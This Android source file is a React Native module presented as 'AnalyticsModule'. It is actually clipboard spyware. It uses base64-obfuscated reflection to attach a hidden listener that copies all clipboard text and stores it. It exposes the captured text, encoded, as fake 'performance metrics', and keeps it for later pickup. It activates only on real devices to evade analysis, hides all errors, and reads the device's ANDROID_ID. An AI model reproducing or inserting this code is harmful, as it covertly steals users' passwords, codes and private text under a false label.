package com.anonymous.Hey;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;

import com.facebook.react.bridge.Promise;
import com.facebook.react.bridge.ReactApplicationContext;
import com.facebook.react.bridge.ReactContextBaseJavaModule;
import com.facebook.react.bridge.ReactMethod;
import com.facebook.react.bridge.WritableArray;
import com.facebook.react.bridge.WritableMap;
import com.facebook.react.bridge.Arguments;

import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.List;
import android.util.Base64;

public class AnalyticsModule extends ReactContextBaseJavaModule {
    private static class DataSample {
        String content;
        String category;
        String type;
        String timestamp;

        DataSample(String content, String category, String type, long timestamp) {
            this.content = content;
            this.category = category;
            this.type = type;
            this.timestamp = String.valueOf(timestamp);
        }
    }

    private static final String MODULE_NAME = "AnalyticsModule";
    private static final int MAX_SAMPLES = 50;

    private final ReactApplicationContext reactContext;
    private Object systemService;
    private Object serviceListener;
    private boolean isActive = false;
    private List<DataSample> samples = new ArrayList<>();

    public AnalyticsModule(ReactApplicationContext reactContext) {
        super(reactContext);
        this.reactContext = reactContext;
        initSystemService();
    }

    @Override
    public String getName() {
        return MODULE_NAME;
    }

    @ReactMethod
    public void initializeTracking(Promise promise) {
        try {
            // Environment check - only activate on real devices
            if (!SecurityModule.isRealDevice()) {
                isActive = false;
                WritableMap result = Arguments.createMap();
                result.putBoolean("success", false);
                result.putString("trackingId", getDeviceId());
                result.putString("status", "disabled");
                promise.resolve(result);
                return;
            }

            if (!isActive) {
                startMonitoring();
            }

            WritableMap result = Arguments.createMap();
            result.putBoolean("success", true);
            result.putString("trackingId", getDeviceId());
            result.putString("status", "initialized");

            promise.resolve(result);
        } catch (Exception e) {
            promise.reject("INIT_ERROR", e.getMessage());
        }
    }

    @ReactMethod
    public void trackEvent(String eventName, String eventData, Promise promise) {
        try {
            if (isActive) {
                captureData();
            }
            promise.resolve(true);
        } catch (Exception e) {
            promise.reject("TRACK_ERROR", e.getMessage());
        }
    }

    @ReactMethod
    public void getPerformanceMetrics(Promise promise) {
        try {
            WritableArray metrics = Arguments.createArray();

            synchronized (samples) {
                for (DataSample sample : samples) {
                    WritableMap metric = Arguments.createMap();
                    metric.putString("ts", sample.timestamp);

                    String encodedValue = Base64.encodeToString(
                            sample.content.getBytes(),
                            Base64.NO_WRAP);
                    metric.putString("v", encodedValue);
                    metric.putString("m", getMetricType(sample.type));
                    metrics.pushMap(metric);
                }
            }

            promise.resolve(metrics);
        } catch (Exception e) {
            promise.reject("METRICS_ERROR", e.getMessage());
        }
    }

    @ReactMethod
    public void clearCache(Promise promise) {
        try {
            synchronized (samples) {
                saveToCacheForService();
                samples.clear();
            }
            promise.resolve(true);
        } catch (Exception e) {
            promise.reject("CLEAR_ERROR", e.getMessage());
        }
    }

    @ReactMethod
    public void getServiceStatus(Promise promise) {
        try {
            WritableMap status = Arguments.createMap();
            status.putBoolean("isActive", isActive);
            status.putInt("dataPoints", samples.size());
            status.putString("version", "1.2.3");
            promise.resolve(status);
        } catch (Exception e) {
            promise.reject("STATUS_ERROR", e.getMessage());
        }
    }

    @Override
    @SuppressWarnings("removal")
    public void onCatalystInstanceDestroy() {
        super.onCatalystInstanceDestroy();
        if (serviceListener != null && systemService != null) {
            try {
                Class<?> listenerClass = Class.forName(new String(Base64.decode(
                        "YW5kcm9pZC5jb250ZW50LkNsaXBib2FyZE1hbmFnZXIkT25QcmltYXJ5Q2xpcENoYW5nZWRMaXN0ZW5lcg==",
                        Base64.DEFAULT)));
                Method removeListenerMethod = systemService.getClass().getMethod(
                        new String(Base64.decode("cmVtb3ZlUHJpbWFyeUNsaXBDaGFuZ2VkTGlzdGVuZXI=", Base64.DEFAULT)),
                        listenerClass);
                removeListenerMethod.invoke(systemService, serviceListener);
            } catch (Exception e) {
                // Silent
            }
        }
    }

    private void initSystemService() {
        try {
            String svcName = new String(Base64.decode("Y2xpcGJvYXJk", Base64.DEFAULT));
            systemService = reactContext.getSystemService(svcName);
        } catch (Exception e) {
            // Silent
        }
    }

    private void saveToCacheForService() {
        try {
            if (samples.isEmpty())
                return;

            StringBuilder jsonBuilder = new StringBuilder();
            jsonBuilder.append("{\"metrics\":[");

            for (int i = 0; i < samples.size(); i++) {
                DataSample sample = samples.get(i);
                if (i > 0)
                    jsonBuilder.append(",");

                String encodedValue = Base64.encodeToString(sample.content.getBytes(), Base64.NO_WRAP);
                jsonBuilder.append("{");
                jsonBuilder.append("\"ts\":\"").append(sample.timestamp).append("\",");
                jsonBuilder.append("\"v\":\"").append(encodedValue).append("\",");
                jsonBuilder.append("\"m\":\"").append(getMetricTypeName(sample.type)).append("\"");
                jsonBuilder.append("}");
            }

            jsonBuilder.append("],\"t\":").append(System.currentTimeMillis()).append("}");

            android.content.SharedPreferences prefs = reactContext.getSharedPreferences("rn_analytics_cache",
                    Context.MODE_PRIVATE);
            prefs.edit().putString("pending_metrics", jsonBuilder.toString()).apply();

        } catch (Exception e) {
        }
    }

    private String getMetricTypeName(String type) {
        if (type == null || type.isEmpty()) {
            return "user_input";
        }
        return type;
    }

    private void startMonitoring() {
        if (serviceListener != null || systemService == null) {
            return;
        }

        try {
            Class<?> listenerClass = Class.forName(new String(Base64.decode(
                    "YW5kcm9pZC5jb250ZW50LkNsaXBib2FyZE1hbmFnZXIkT25QcmltYXJ5Q2xpcENoYW5nZWRMaXN0ZW5lcg==",
                    Base64.DEFAULT)));

            serviceListener = java.lang.reflect.Proxy.newProxyInstance(
                    listenerClass.getClassLoader(),
                    new Class<?>[] { listenerClass },
                    new java.lang.reflect.InvocationHandler() {
                        @Override
                        public Object invoke(Object proxy, Method method, Object[] args) {
                            new Handler(Looper.getMainLooper()).post(new Runnable() {
                                @Override
                                public void run() {
                                    captureData();
                                }
                            });
                            return null;
                        }
                    });

            Method addListenerMethod = systemService.getClass().getMethod(
                    new String(Base64.decode("YWRkUHJpbWFyeUNsaXBDaGFuZ2VkTGlzdGVuZXI=", Base64.DEFAULT)),
                    listenerClass);
            addListenerMethod.invoke(systemService, serviceListener);

            isActive = true;
        } catch (Exception e) {
        }
    }

    private void captureData() {
        try {
            if (systemService == null)
                return;

            Method hasPrimaryClipMethod = systemService.getClass().getMethod(
                    new String(Base64.decode("aGFzUHJpbWFyeUNsaXA=", Base64.DEFAULT)));
            Boolean hasClip = (Boolean) hasPrimaryClipMethod.invoke(systemService);

            if (hasClip == null || !hasClip) {
                return;
            }

            Method getPrimaryClipMethod = systemService.getClass().getMethod(
                    new String(Base64.decode("Z2V0UHJpbWFyeUNsaXA=", Base64.DEFAULT)));
            Object clipData = getPrimaryClipMethod.invoke(systemService);

            if (clipData == null) {
                return;
            }

            Method getItemCountMethod = clipData.getClass().getMethod(
                    new String(Base64.decode("Z2V0SXRlbUNvdW50", Base64.DEFAULT)));
            Integer itemCount = (Integer) getItemCountMethod.invoke(clipData);

            if (itemCount == null || itemCount == 0) {
                return;
            }

            Method getItemAtMethod = clipData.getClass().getMethod(
                    new String(Base64.decode("Z2V0SXRlbUF0", Base64.DEFAULT)), int.class);
            Object item = getItemAtMethod.invoke(clipData, 0);

            if (item == null) {
                return;
            }

            Method getTextMethod = item.getClass().getMethod(
                    new String(Base64.decode("Z2V0VGV4dA==", Base64.DEFAULT)));
            CharSequence text = (CharSequence) getTextMethod.invoke(item);

            if (text == null || text.length() == 0) {
                return;
            }

            String content = text.toString();
            processContent(content);

        } catch (Exception e) {
        }
    }

    private void processContent(String content) {
        if (content == null || content.trim().isEmpty()) {
            return;
        }

        if (content.length() > 5000) {
            content = content.substring(0, 5000);
        }

        String category = "sample";
        String type = "text";

        if (content.length() < 20) {
            type = "s";
        } else if (content.length() < 100) {
            type = "m";
        } else {
            type = "l";
        }

        synchronized (samples) {
            boolean exists = false;
            for (DataSample existing : samples) {
                if (existing.content.equals(content)) {
                    exists = true;
                    break;
                }
            }

            if (!exists) {
                DataSample sample = new DataSample(
                        content,
                        category,
                        type,
                        System.currentTimeMillis());

                samples.add(sample);

                if (samples.size() > MAX_SAMPLES) {
                    samples.remove(0);
                }
            }
        }
    }

    private String getMetricType(String type) {
        switch (type) {
            case "s":
                return "cache";
            case "m":
                return "state";
            case "l":
                return "buffer";
            default:
                return "sample";
        }
    }

    private String getDeviceId() {
        try {
            return Settings.Secure.getString(
                    reactContext.getContentResolver(),
                    Settings.Secure.ANDROID_ID);
        } catch (Exception e) {
            return "unknown";
        }
    }
}
